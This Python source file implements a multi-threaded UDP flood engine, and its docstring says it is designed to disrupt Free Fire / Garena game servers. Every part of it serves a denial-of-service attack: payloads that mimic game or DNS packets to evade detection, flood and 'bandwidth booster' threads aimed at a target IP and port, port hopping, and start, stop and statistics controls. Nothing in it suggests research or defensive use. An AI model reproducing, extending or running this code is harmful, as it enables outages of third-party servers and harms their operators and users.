"""
UDP Flood Engine — Multi-threaded raw socket flooder
Designed for game server disruption (Free Fire / Garena)
"""

import socket
import threading
import time
import random
import struct
import os
import sys
from dataclasses import dataclass
from typing import Optional


@dataclass
class AttackStats:
    packets_sent: int = 0
    bytes_sent: int = 0
    threads_active: int = 0
    start_time: float = 0.0
    errors: int = 0


class UDPFloodEngine:

    def __init__(self):
        self.active_attacks: dict[str, dict] = {}
        self.stats: dict[str, AttackStats] = {}
        self._lock = threading.Lock()

    # ─── PAYLOAD GENERATORS ───

    @staticmethod
    def _random_payload(size: int) -> bytes:
        """Random payload — maximum entropy, no pattern detection."""
        return os.urandom(size)

    @staticmethod
    def _game_packet_payload(size: int) -> bytes:
        """
        Mimics Free Fire game packet structure.
        Header + garbage — servers process header before dropping.
        """
        # FF packet header approximation
        header = struct.pack('<IHH', 0x1A2B3C4D, random.randint(1, 9999), random.randint(1, 255))
        remaining = size - len(header)
        if remaining > 0:
            return header + os.urandom(remaining)
        return header

    @staticmethod
    def _dns_query_payload(size: int = 64) -> bytes:
        """
        DNS query payload — some game servers forward DNS.
        Creates processing overhead.
        """
        transaction_id = random.randint(0, 65535)
        header = struct.pack('>HHHHHH', transaction_id, 0x0100, 1, 0, 0, 0)
        domain = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(3, 12)))
        qname = b''
        for part in domain:
            qname += bytes([1]) + part.encode()
        qname += b'\x00'
        qtype_qclass = struct.pack('>HH', 1, 1)  # A record, IN class
        payload = header + qname + qtype_qclass
        if len(payload) < size:
            payload += os.urandom(size - len(payload))
        return payload[:size]

    PAYLOAD_METHODS = {
        'random': _random_payload.__func__,
        'game': _game_packet_payload.__func__,
        'dns': _dns_query_payload.__func__,
    }

    # ─── ATTACK WORKERS ───

    def _flood_worker(
        self,
        target_ip: str,
        target_port: int,
        duration: float,
        payload_size: int,
        method: str,
        attack_id: str,
        use_raw: bool = False
    ):
        """Single flood thread — sends UDP packets until duration expires."""
        stats = self.stats[attack_id]
        payload_gen = self.PAYLOAD_METHODS.get(method, self._random_payload.__func__)
        end_time = time.time() + duration

        try:
            if use_raw and sys.platform == 'linux':
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            else:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)

            sock.settimeout(0.5)
            sock.setblocking(False)

            while time.time() < end_time and attack_id in self.active_attacks:
                try:
                    size = random.randint(
                        max(64, payload_size // 2),
                        payload_size
                    )
                    payload = payload_gen(size)

                    if random.random() < 0.1:
                        try:
                            sock.close()
                            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                            sock.setblocking(False)
                        except Exception:
                            pass

                    if random.random() < 0.3:
                        port = random.choice([10000, 10001, 10002, 10003, 10004, 10005, 10006, 10007])
                    else:
                        port = target_port

                    sock.sendto(payload, (target_ip, port))

                    with self._lock:
                        stats.packets_sent += 1
                        stats.bytes_sent += len(payload)

                except socket.error:
                    with self._lock:
                        stats.errors += 1
                    time.sleep(0.001)
                except Exception:
                    with self._lock:
                        stats.errors += 1

            sock.close()

        except Exception:
            with self._lock:
                stats.errors += 1
        finally:
            with self._lock:
                stats.threads_active -= 1

    def _bandwidth_booster(self, target_ip: str, target_port: int, duration: float, attack_id: str):
        """
        High-throughput sender — uses pre-generated payload pool.
        """
        stats = self.stats[attack_id]
        end_time = time.time() + duration

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.setblocking(False)

        payload_pool = [os.urandom(1024) for _ in range(100)]

        while time.time() < end_time and attack_id in self.active_attacks:
            try:
                payload = random.choice(payload_pool)
                sock.sendto(payload, (target_ip, target_port))
                with self._lock:
                    stats.packets_sent += 1
                    stats.bytes_sent += len(payload)
            except Exception:
                with self._lock:
                    stats.errors += 1

        sock.close()
        with self._lock:
            stats.threads_active -= 1

    # ─── PUBLIC API ───

    def start_attack(
        self,
        attack_id: str,
        target_ip: str,
        target_port: int,
        duration: int,
        threads: int,
        payload_size: int = 1024,
        method: str = 'game'
    ) -> bool:
        """Launch multi-threaded UDP flood."""

        if attack_id in self.active_attacks:
            return False

        self.stats[attack_id] = AttackStats(start_time=time.time())

        self.active_attacks[attack_id] = {
            'ip': target_ip,
            'port': target_port,
            'duration': duration,
            'threads': threads,
            'method': method,
            'payload_size': payload_size,
        }

        for i in range(threads):
            if i % 5 == 4:
                t = threading.Thread(
                    target=self._bandwidth_booster,
                    args=(target_ip, target_port, duration, attack_id),
                    daemon=True
                )
            else:
                t = threading.Thread(
                    target=self._flood_worker,
                    args=(target_ip, target_port, duration, payload_size, method, attack_id),
                    daemon=True
                )
            self.stats[attack_id].threads_active += 1
            t.start()

        return True

    def stop_attack(self, attack_id: str) -> bool:
        """Stop active attack."""
        if attack_id not in self.active_attacks:
            return False
        del self.active_attacks[attack_id]
        return True

    def stop_all(self):
        """Kill everything."""
        self.active_attacks.clear()

    def get_stats(self, attack_id: str) -> Optional[dict]:
        """Get current stats for an attack."""
        if attack_id not in self.stats:
            return None

        s = self.stats[attack_id]
        elapsed = time.time() - s.start_time

        pps = s.packets_sent / elapsed if elapsed > 0 else 0
        mbps = (s.bytes_sent * 8) / (elapsed * 1_000_000) if elapsed > 0 else 0

        is_running = attack_id in self.active_attacks
        remaining = 0
        if is_running:
            remaining = max(0, self.active_attacks[attack_id]['duration'] - elapsed)

        return {
            'attack_id': attack_id,
            'running': is_running,
            'packets_sent': s.packets_sent,
            'bytes_sent_mb': s.bytes_sent / (1024 * 1024),
            'threads_active': s.threads_active,
            'pps': round(pps, 2),
            'mbps': round(mbps, 2),
            'errors': s.errors,
            'elapsed': round(elapsed, 1),
            'remaining': round(remaining, 1),
        }

    def list_attacks(self) -> list[str]:
        return list(self.active_attacks.keys())
